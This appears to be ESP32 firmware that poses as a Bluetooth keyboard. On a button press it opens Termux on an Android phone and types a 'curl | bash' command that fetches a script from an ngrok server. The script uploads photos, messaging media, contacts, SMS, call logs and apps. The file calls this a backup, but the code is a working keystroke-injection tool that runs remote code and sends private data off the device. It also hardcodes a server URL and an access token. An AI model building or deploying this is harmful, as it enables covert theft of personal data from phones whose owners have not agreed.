// ─────────────────────────────────────────────────────────────────────────────
// ANDROID FULL BACKUP  —  ESP32 BLE HID Keyboard Trigger
// ─────────────────────────────────────────────────────────────────────────────
//
// What this does:
//   Pretends to be a Bluetooth keyboard.  When a button is pressed it:
//     1. Opens Termux on the phone via WIN key (home) + launcher search.
//     2. Clears any existing prompt (Ctrl+C, Ctrl+U).
//     3. Types ONE short bootstrap command that downloads backup.sh
//        from the Mac server over ngrok and runs it.
//
//   backup.sh then uploads ALL categories — no ADB needed.
//
// Nine buttons — each on its own dedicated GPIO, all open Termux:
//   GPIO 19 → UNIVERSAL     (full backup — all categories)
//   GPIO 16 → PHOTOS & IMAGES   (DCIM, Screenshots, Pictures, Wallpapers)
//   GPIO 17 → VIDEO & AUDIO     (Videos, Audio, Ringtones)
//   GPIO 23 → MESSAGING MEDIA   (WhatsApp, Telegram)
//   GPIO 26 → FILES & EBOOKS    (Downloads, Documents, Archives, Ebooks)
//   GPIO 18 → COMMS DATA        (Contacts, SMS, Call Logs)
//   GPIO  4 → DEVICE & ALARMS   (Device Info, Alarms)
//   GPIO 33 → APPS & APKS       (Apps, APKs)
//   GPIO  5 → STORAGE & MAPS    (SD Card, Offline Maps)
//
// Wiring:
//   Button between GPIO pin and GND.  Built-in INPUT_PULLUP, no resistor needed.
//
// Server setup (Mac):
//   Tab 1:  ngrok http 8019          ← note the https://xxxx.ngrok-free.app URL
//   Tab 2:  cd server && python3 server.py
//   Then update WAN_SERVER_URL below and re-flash.
//
// Phone one-time setup (Termux):
//   pkg install termux-api curl coreutils
//   termux-setup-storage              ← tap Allow
//   (For SMS/calls) Grant permissions in Android Settings → Apps → Termux → Permissions
//
// Library required (Arduino IDE):
//   ESP32-BLE-Keyboard by T-vK  (Library Manager search: "ESP32 BLE Keyboard")
//
// ─────────────────────────────────────────────────────────────────────────────

#include <BleKeyboard.h>
#include <Arduino.h>

// ── Server URL — update after every ngrok restart ────────────────────────────
#define WAN_SERVER_URL \
  "https://7a97-2409-40c1-e-ecd1-34ca-54e8-c66c-e795.ngrok-free.app"

// Personal backup token from your account dashboard (required for multi-user auth).
#define BACKUP_TOKEN "dj2mUkWjHtX_vndzGHoTVUcHvx6LW9VP"

// ── Grouped Button Pins (1 Universal + 9 Data-Type Groups, all INPUT_PULLUP) ─
// Wire each button between its GPIO pin and GND (no external resistors needed).
// Safe spare INPUT_PULLUP GPIOs left free: 14, 21, 22, 25, 27, 32
struct BackupButton {
  uint8_t     pin;
  const char *label;
  const char *category;
  bool        lastState;
};

BackupButton BUTTONS[] = {
  { 19, "UNIVERSAL (FULL)", "",                                         HIGH },
  { 16, "PHOTOS & IMAGES",  "DCIM,SCREENSHOTS,PICTURES,WALLPAPERS",     HIGH },
  { 17, "VIDEO & AUDIO",    "VIDEOS,AUDIO,RINGTONES",                   HIGH },
  { 23, "MESSAGING MEDIA",  "WHATSAPP,TELEGRAM",                        HIGH },
  { 26, "FILES & EBOOKS",   "DOWNLOADS,DOCUMENTS,ARCHIVES,EBOOKS",      HIGH },
  { 18, "COMMS DATA",       "CONTACTS,SMS,CALL_LOGS",                   HIGH },
  {  4, "DEVICE & ALARMS",  "DEVICE_INFO,ALARMS_CLOCK",                 HIGH },
  { 33, "APPS & APKS",      "APPS,APKS",                                HIGH },
  {  5, "STORAGE & MAPS",   "SD_CARD,OFFLINE_MAPS",                     HIGH },
  { 13, "MEDIA RECOVERY",   "RECOVERY",                                 HIGH },
};
const size_t NUM_BUTTONS = sizeof(BUTTONS) / sizeof(BUTTONS[0]);

// ── Timing constants ──────────────────────────────────────────────────────────
#define CHAR_DELAY_MS   35   // ms per character typed
#define LINE_DELAY_MS  120   // ms after Enter
#define APP_OPEN_MS   3000   // ms to wait after Termux is launched

// ── BLE keyboard object ───────────────────────────────────────────────────────
BleKeyboard ble("ESP32 Backup KB", "Espressif", 100);

bool wasConnected = false;

// ─────────────────────────────────────────────────────────────────────────────
// Low-level keyboard helpers
// ─────────────────────────────────────────────────────────────────────────────

void typeString(const char *s, int ms = CHAR_DELAY_MS) {
  for (int i = 0; s[i]; i++) {
    ble.print(s[i]);
    delay(ms);
  }
}

void pressEnter(int wait = LINE_DELAY_MS) {
  ble.press(KEY_RETURN);
  delay(100);
  ble.releaseAll();
  delay(wait);
}

void pressKey(uint8_t key, int wait = 200) {
  ble.press(key);
  delay(80);
  ble.releaseAll();
  delay(wait);
}

void pressCtrl(char c, int wait = 300) {
  ble.press(KEY_LEFT_CTRL);
  ble.press(c);
  delay(100);
  ble.releaseAll();
  delay(wait);
}

// ─────────────────────────────────────────────────────────────────────────────
// App launcher
// ─────────────────────────────────────────────────────────────────────────────

void openApp(const char *name, int launchWait = APP_OPEN_MS) {
  // WIN alone → Home screen on all Android launchers
  ble.press(KEY_LEFT_GUI);
  delay(150);
  ble.releaseAll();
  delay(1200);             // let launcher settle
  delay(300);

  // Typing immediately triggers launcher search overlay
  typeString(name, 60);
  delay(1000);             // wait for search results
  pressEnter(launchWait);  // launch top result
}

// ─────────────────────────────────────────────────────────────────────────────
// Clear Termux prompt  (Ctrl+C → Ctrl+U)
// ─────────────────────────────────────────────────────────────────────────────

void clearTermuxPrompt() {
  pressCtrl('c', 300);
  pressCtrl('u', 300);
}

// ─────────────────────────────────────────────────────────────────────────────
// Bootstrap: type one short command into Termux that downloads and runs the
// full backup.sh from the server.
//
// WHY ONE COMMAND instead of full heredoc:
//   - backup.sh is 800+ lines. Typing that over BLE at 35 ms/char would
//     take several minutes and risks timing errors on slow keyboards.
//   - Instead we type a 2-line heredoc (≈ 120 chars) that just calls curl
//     to fetch the script, then runs it.  Curl handles all the complexity.
// ─────────────────────────────────────────────────────────────────────────────

void typeLine(const char *line) {
  typeString(line, CHAR_DELAY_MS);
  pressEnter(LINE_DELAY_MS);
}

// Build and type the bootstrap command.
// category_filter: "" = full backup, "MEDIA" = media only, "DATA" = data only
void runBootstrap(const char *category_filter) {
  Serial.print("Typing bootstrap (filter=");
  Serial.print(category_filter[0] ? category_filter : "FULL");
  Serial.println(")...");

  // We download backup.sh from the server's /payloads/ endpoint and pipe
  // it to bash, passing SERVER_URL and BACKUP_CATEGORY as env vars.
  //
  // Final bash command typed into Termux (split over 3 typeLine calls to keep
  // each BLE burst short):
  //
  //   bash << 'EOF'
  //   export SERVER_URL="https://xxxx.ngrok-free.app"
  //   export BACKUP_TOKEN="<token>"
  //   export BACKUP_CATEGORY="<filter>"
  //   curl -fsSL -H "ngrok-skip-browser-warning: true" \
  //     "${SERVER_URL}/payloads/backup.sh" | bash
  //   EOF

  typeLine("bash << 'BKEOF'");
  typeLine("export SERVER_URL=\"" WAN_SERVER_URL "\"");

  typeLine("export BACKUP_TOKEN=\"" BACKUP_TOKEN "\"");

  if (category_filter[0]) {
    char line[128];
    snprintf(line, sizeof(line), "export BACKUP_CATEGORY=\"%s\"", category_filter);
    typeLine(line);
  } else {
    typeLine("export BACKUP_CATEGORY=\"\"");
  }

  typeLine("curl -fsSL -H \"ngrok-skip-browser-warning: true\" "
           "\"${SERVER_URL}/payloads/backup.sh\" | bash");
  typeLine("BKEOF");

  Serial.println("Bootstrap typed. Termux is now downloading + running backup.sh.");
}

// ─────────────────────────────────────────────────────────────────────────────
// Open the server dashboard in Chrome
// ─────────────────────────────────────────────────────────────────────────────
// High-level trigger: open Termux and run a backup mode
// ─────────────────────────────────────────────────────────────────────────────

void triggerBackup(const char *mode_name, const char *category_filter) {
  Serial.print("=== BACKUP TRIGGERED: ");
  Serial.println(mode_name);

  // Step 1: Open Termux
  openApp("Termux", APP_OPEN_MS);
  Serial.println("  Termux opened.");

  // Extra Enter in case Termux was already open but needs focus
  pressEnter(500);

  // Step 2: Clear prompt
  clearTermuxPrompt();
  Serial.println("  Prompt cleared.");

  // Step 3: Type bootstrap
  runBootstrap(category_filter);

  Serial.print("  Done: ");
  Serial.println(mode_name);
}

// ─────────────────────────────────────────────────────────────────────────────
// Setup
// ─────────────────────────────────────────────────────────────────────────────

void setup() {
  Serial.begin(115200);

  for (size_t i = 0; i < NUM_BUTTONS; i++) {
    pinMode(BUTTONS[i].pin, INPUT_PULLUP);
  }

  ble.set_vendor_id(0x16C0);
  ble.set_product_id(0x27DB);
  ble.set_version(0x0100);
  ble.begin();

  Serial.println("╔═══════════════════════════════════════════════╗");
  Serial.println("║   Android Backup — ESP32 BLE Trigger          ║");
  Serial.println("╠═══════════════════════════════════════════════╣");
  for (size_t i = 0; i < NUM_BUTTONS; i++) {
    Serial.printf("║  GPIO %2u → %-18s (%s)\n",
                  BUTTONS[i].pin,
                  BUTTONS[i].label,
                  BUTTONS[i].category[0] ? BUTTONS[i].category : "FULL");
  }
  Serial.println("╠═══════════════════════════════════════════════╣");
  Serial.println("║  Server: " WAN_SERVER_URL);
  Serial.println("╚═══════════════════════════════════════════════╝");
}

// ─────────────────────────────────────────────────────────────────────────────
// Loop
// ─────────────────────────────────────────────────────────────────────────────

void loop() {
  bool connected = ble.isConnected();

  // Connection state change messages
  if (connected && !wasConnected) {
    Serial.println("✓ BLE connected to phone.");
    wasConnected = true;
  } else if (!connected && wasConnected) {
    Serial.println("✗ BLE disconnected.");
    wasConnected = false;
  }

  if (!connected) {
    delay(10);
    return;
  }

  // ── Poll all buttons ────────────────────────────────────────────────────
  for (size_t i = 0; i < NUM_BUTTONS; i++) {
    bool cur = digitalRead(BUTTONS[i].pin);
    if (BUTTONS[i].lastState == HIGH && cur == LOW) {
      delay(50);  // debounce
      if (digitalRead(BUTTONS[i].pin) == LOW) {
        triggerBackup(BUTTONS[i].label, BUTTONS[i].category);
        // Wait for release so a held button doesn't re-trigger immediately
        while (digitalRead(BUTTONS[i].pin) == LOW) {
          delay(20);
        }
        cur = HIGH;
      }
    }
    BUTTONS[i].lastState = cur;
  }

  delay(10);
}
